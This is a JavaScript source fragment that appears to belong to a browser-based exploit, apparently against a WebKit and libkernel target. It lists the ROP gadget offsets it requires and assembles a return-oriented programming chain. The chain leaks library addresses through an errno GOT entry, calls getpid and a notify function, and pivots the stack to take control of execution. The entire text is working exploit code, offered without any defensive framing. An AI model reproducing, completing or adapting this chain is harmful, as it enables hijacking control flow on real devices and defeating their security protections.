//#region Constants
const ROP_REQUIRED_OFFSETS = [
  'wk_pop_rdi_ret',
  'wk_pop_rsi_ret',
  'wk_pop_rdx_ret',
  'wk_pop_rcx_ret',
  'wk_store_rax_ret',
  'wk_load_rax_rdi_ret',
  'wk_ret',
  'wk_errno_got',
  'lk_errno',
  'lk_notify',
  'add_rax_rcx_ret',
  'push_rax_ret',
  'lk_getpid',
  'wk_pop_rax_ret',
  'wk_pop_r14_ret',
  'wk_leave_ret',
  'jmp_rcx',
];
//#endregion
//#region ROP
function requireOffsets(offsets, keys) {
  for (const key of keys) {
    if (typeof offsets[key] !== 'number') fail('Missing offset: ' + key);
  }
}

function buildRopQwords(moduleBase, chunkBase, requestAddr) {
  const LAYOUT = activeLayout();
  const OFFSETS = activeOffsets();
  requireOffsets(OFFSETS, ROP_REQUIRED_OFFSETS);
  const m = BigInt(moduleBase);
  const U = BigInt(chunkBase) + BigInt(LAYOUT.dataDelta);
  const req = BigInt(requestAddr);
  const q = [];
  const P = (x) => q.push(BigInt.asUintN(64, BigInt(x)));
  const G = (rva) => m + BigInt(rva);

  P(G(OFFSETS.wk_pop_rax_ret));
  P(0n);
  P(G(OFFSETS.wk_ret));
  P(G(OFFSETS.wk_pop_rdi_ret));
  P(G(OFFSETS.wk_errno_got));
  P(G(OFFSETS.wk_load_rax_rdi_ret));
  P(G(OFFSETS.wk_pop_rcx_ret));
  P(BigInt(OFFSETS.lk_getpid) - BigInt(OFFSETS.lk_errno));
  P(G(OFFSETS.add_rax_rcx_ret));
  P(G(OFFSETS.push_rax_ret));
  P(G(OFFSETS.wk_pop_rdi_ret));
  P(U + BigInt(LAYOUT.objects.r1));
  P(G(OFFSETS.wk_store_rax_ret));
  P(G(OFFSETS.wk_pop_rdi_ret));
  P(G(OFFSETS.wk_errno_got));
  P(G(OFFSETS.wk_load_rax_rdi_ret));
  P(G(OFFSETS.wk_pop_rcx_ret));
  P(BigInt(OFFSETS.lk_notify) - BigInt(OFFSETS.lk_errno));
  P(G(OFFSETS.add_rax_rcx_ret));
  P(G(OFFSETS.wk_pop_rdi_ret));
  P(0n);
  P(G(OFFSETS.wk_pop_rsi_ret));
  P(req);
  P(G(OFFSETS.wk_pop_rdx_ret));
  P(BigInt(LAYOUT.notifySize));
  P(G(OFFSETS.wk_pop_rcx_ret));
  P(0n);
  P(G(OFFSETS.push_rax_ret));
  P(G(OFFSETS.wk_pop_rdi_ret));
  P(U + BigInt(LAYOUT.objects.r2));
  P(G(OFFSETS.wk_store_rax_ret));
  P(G(OFFSETS.wk_pop_r14_ret));
  P(U + BigInt(LAYOUT.objects.sf));
  P(G(OFFSETS.wk_pop_rcx_ret));
  P(G(OFFSETS.wk_leave_ret));
  P(G(OFFSETS.wk_pop_rax_ret));
  P(100n);
  P(G(OFFSETS.jmp_rcx));

  return { q, chainBytes: q.length * 8 };
}
//#endregion
